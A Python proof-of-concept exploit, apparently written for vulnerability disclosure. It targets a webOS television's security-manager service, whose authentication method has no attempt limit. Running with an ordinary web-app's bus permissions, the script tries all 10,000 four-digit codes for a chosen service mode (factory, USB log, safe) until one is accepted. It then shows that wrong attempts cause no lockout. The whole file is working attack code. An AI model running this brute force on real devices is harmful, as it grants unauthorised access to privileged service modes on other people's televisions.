#!/usr/bin/env python3
"""securitymanager accessusb/requestAuthentication has no attempt limit, so an app can find a service-mode code online.

Run this on the television with /usr/bin/python3.10, as any user. If you run
it as root, all bus calls come from a forked child that first drops to
--uid/--gid (default 505, the uid of the web application runtime).

accessusb/requestAuthentication {"mode": M, "password": C} compares a
4-character code C with a stored hash for mode M. The handler does not read
the attempt counter or the lockout time that getStatus reports, and the code
space of the shipped codes is 10,000 digit strings. So a caller can try every
code in turn.

The child registers under a name with only the compat public and private
groups (com.webos.app.webapphost-*, the grant of an ordinary web app), checks
that an ungranted control name is refused, and then sends codes 0000 to 9999
for one mode, in random order, until one is accepted. It then sends --after more wrong codes
and the accepted code again, to show that the wrong attempts did not lock
the mode.

PASS means: a code was accepted after N rejected attempts with no lockout,
and the same code was accepted again after further wrong attempts. The code
is masked unless you give --show-code.
"""

import argparse
import json
import random
import sys
import time

SM = "luna://com.webos.service.sm/accessusb"

# ---------------------------------------------------------------------------
# Minimal luna-service2 client. It uses ctypes only, so nothing is installed
# on the television. Run the script with /usr/bin/python3.10: the hub finds
# the role of the caller from /proc/<pid>/exe, and the shipped role of that
# interpreter is "type": "regular". The hub thus applies the normal
# access-control groups to each call.
# ---------------------------------------------------------------------------
LS_LIB = "/usr/lib/libluna-service2.so.3"
GLIB_LIB = "/usr/lib/libglib-2.0.so.0"
HUB_DENIAL = "Denied method call"


class Bus(object):
    """One registration on the bus under a chosen service name."""

    def __init__(self, name):
        import ctypes
        self.ct = ctypes
        self.ls = ctypes.CDLL(LS_LIB)
        self.gl = ctypes.CDLL(GLIB_LIB)

        class LSError(ctypes.Structure):
            _fields_ = [("error_code", ctypes.c_int), ("message", ctypes.c_char_p),
                        ("file", ctypes.c_char_p), ("line", ctypes.c_int),
                        ("func", ctypes.c_char_p), ("padding", ctypes.c_void_p),
                        ("magic", ctypes.c_ulong)]

        self.err = LSError()
        self.ls.LSErrorInit(ctypes.byref(self.err))
        self.handle = ctypes.c_void_p()
        if not self.ls.LSRegister(name.encode(), ctypes.byref(self.handle),
                                  ctypes.byref(self.err)):
            raise RuntimeError("LSRegister failed: %s" % self._msg())
        self.gl.g_main_loop_new.restype = ctypes.c_void_p
        self.loop = ctypes.c_void_p(self.gl.g_main_loop_new(None, 0))
        self.ls.LSGmainAttach(self.handle, self.loop, ctypes.byref(self.err))
        self.ls.LSMessageGetPayload.restype = ctypes.c_char_p
        self.replies = []
        reply_t = ctypes.CFUNCTYPE(ctypes.c_bool, ctypes.c_void_p, ctypes.c_void_p,
                                   ctypes.c_void_p)
        timer_t = ctypes.CFUNCTYPE(ctypes.c_int, ctypes.c_void_p)
        self._reply_cb = reply_t(self._on_reply)
        self._timer_cb = timer_t(self._on_timeout)

    def _msg(self):
        return (self.err.message or b"").decode("utf-8", "replace")

    def _on_reply(self, _handle, message, _ctx):
        payload = self.ls.LSMessageGetPayload(message) or b""
        self.replies.append(payload.decode("utf-8", "replace"))
        self.gl.g_main_loop_quit(self.loop)
        return True

    def _on_timeout(self, _data):
        self.gl.g_main_loop_quit(self.loop)
        return 0

    def call(self, uri, payload, timeout=8):
        """Return the reply text, or None if no reply came within timeout."""
        ct = self.ct
        self.replies = []
        token = ct.c_ulong(0)
        if not self.ls.LSCallOneReply(self.handle, uri.encode(), payload.encode(),
                                      self._reply_cb, None, ct.byref(token),
                                      ct.byref(self.err)):
            return "CALL-FAILED: " + self._msg()
        timer = self.gl.g_timeout_add_seconds(int(timeout), self._timer_cb, None)
        self.gl.g_main_loop_run(self.loop)
        if self.replies:
            self.gl.g_source_remove(timer)
            return self.replies[0]
        return None


def cap_eff():
    try:
        with open("/proc/self/status") as fh:
            for line in fh:
                if line.startswith("CapEff:"):
                    return line.split()[1]
    except OSError:
        pass
    return "?"


def run_as(uid, gid, work):
    """Run work() in a forked child and return its JSON-safe result.

    If the script runs as root, the child drops to uid/gid (setgroups, setgid,
    setuid) before it touches the bus. This clears all capabilities, so the
    child has the privileges of an ordinary app process. The result records
    the uid and CapEff of the child, so the output shows the drop.
    """
    import json
    import os

    rfd, wfd = os.pipe()
    pid = os.fork()
    if pid == 0:
        os.close(rfd)
        try:
            if os.getuid() == 0 and uid is not None:
                os.setgroups([])
                os.setgid(gid)
                os.setuid(uid)
            result = {"uid": os.getuid(), "capeff": cap_eff(), "result": work()}
        except BaseException as exc:  # report it; never raise across the fork
            result = {"uid": os.getuid(), "capeff": cap_eff(), "error": repr(exc)}
        os.write(wfd, json.dumps(result).encode())
        os._exit(0)
    os.close(wfd)
    data = b""
    while True:
        chunk = os.read(rfd, 65536)
        if not chunk:
            break
        data += chunk
    os.close(rfd)
    os.waitpid(pid, 0)
    return json.loads(data.decode() or "{}")


def one_call(uid, gid, name, uri, payload, timeout=8):
    """Register as name in a dropped child, send one call, return the reply."""
    return run_as(uid, gid, lambda: Bus(name).call(uri, payload, timeout))


def is_denied(reply):
    """Only the hub writes this text. Any other reply came from the service."""
    return HUB_DENIAL in (reply or "")


def compact(text):
    return "".join((text or "").split())


def main():
    nonce = "%06x" % random.randrange(1 << 24)
    ap = argparse.ArgumentParser(description=__doc__.split("\n\n")[0],
                                 formatter_class=argparse.RawDescriptionHelpFormatter,
                                 epilog=__doc__.split("\n\n", 1)[1])
    ap.add_argument("--mode", default="usblog", choices=("factory", "usblog", "bno", "safe"),
                    help="mode to search (default: usblog)")
    ap.add_argument("--first", type=int, default=0, help="first code to try (default 0)")
    ap.add_argument("--last", type=int, default=9999, help="last code to try (default 9999)")
    ap.add_argument("--after", type=int, default=50,
                    help="wrong codes to send after the hit (default 50)")
    ap.add_argument("--name", default="com.webos.app.webapphost-poc" + nonce,
                    help="service name with the public and private groups (default: %(default)s)")
    ap.add_argument("--control-name", default="com.example.nogrant.poc" + nonce,
                    help="service name that no permission file grants")
    ap.add_argument("--uid", type=int, default=505,
                    help="uid for the calls when run as root (default 505)")
    ap.add_argument("--gid", type=int, default=505,
                    help="gid for the calls when run as root (default 505)")
    ap.add_argument("--show-code", action="store_true", help="print the code that was found")
    args = ap.parse_args()

    ctl = one_call(args.uid, args.gid, args.control_name, SM + "/getStatus", "{}")
    print("control uid=%s CapEff=%s reply=%s" % (ctl.get("uid"), ctl.get("capeff"),
                                                 ctl.get("result", ctl.get("error"))))

    def accepted(reply):
        return '"returnValue":true' in compact(reply)

    def search():
        bus = Bus(args.name)
        auth = SM + "/requestAuthentication"
        out = {"status_before": bus.call(SM + "/getStatus", "{}")}
        t0 = time.time()
        rejected, replies = 0, {}
        hit = None
        # random order, so that the attempt count does not reveal the code
        order = list(range(args.first, args.last + 1))
        random.shuffle(order)
        for n in order:
            code = "%04d" % n
            reply = bus.call(auth, json.dumps({"mode": args.mode, "password": code}))
            if accepted(reply):
                hit = code
                break
            rejected += 1
            key = compact(reply)[:120]
            replies[key] = replies.get(key, 0) + 1
        out.update({"rejected_before_hit": rejected, "seconds": round(time.time() - t0, 1),
                    "reject_replies": replies, "hit": hit})
        if hit is None:
            return out
        wrong = [c for c in ("%04d" % n for n in range(10000)) if c != hit][:args.after]
        extra = [accepted(bus.call(auth, json.dumps({"mode": args.mode, "password": c})))
                 for c in wrong]
        out["after_wrong_accepted"] = sum(extra)
        out["hit_again"] = accepted(bus.call(auth, json.dumps({"mode": args.mode,
                                                               "password": hit})))
        out["status_after"] = bus.call(SM + "/getStatus", "{}")
        return out

    res = run_as(args.uid, args.gid, search)
    print("app     uid=%s CapEff=%s name=%s mode=%s" % (res.get("uid"), res.get("capeff"),
                                                       args.name, args.mode))
    if "error" in res:
        print("ERROR: %s" % res["error"])
        return 1
    out = res["result"]
    hit = out.get("hit")
    shown = hit if (hit and args.show_code) else ("****" if hit else None)
    print("status before : %s" % compact(out.get("status_before")))
    print("rejected      : %d attempts in %ss" % (out["rejected_before_hit"], out["seconds"]))
    for reply, count in sorted(out["reject_replies"].items()):
        print("  %5d x %s" % (count, reply))
    print("accepted code : %s" % shown)
    if hit:
        print("then %d more wrong codes (accepted: %d), then the code again: %s" % (
            args.after, out["after_wrong_accepted"],
            "ACCEPTED" if out["hit_again"] else "rejected"))
        print("status after  : %s" % compact(out.get("status_after")))

    if not is_denied(ctl.get("result")):
        print("INCONCLUSIVE: the control name was not refused by the hub.")
        return 2
    if hit and out["hit_again"]:
        print("PASS: the %s code was found online after %d rejected attempts with no "
              "lockout, and it was still accepted after %d more wrong attempts." % (
                  args.mode, out["rejected_before_hit"], args.after))
        return 0
    print("FAIL: no code accepted, or the mode locked after wrong attempts.")
    return 1


if __name__ == "__main__":
    sys.exit(main())
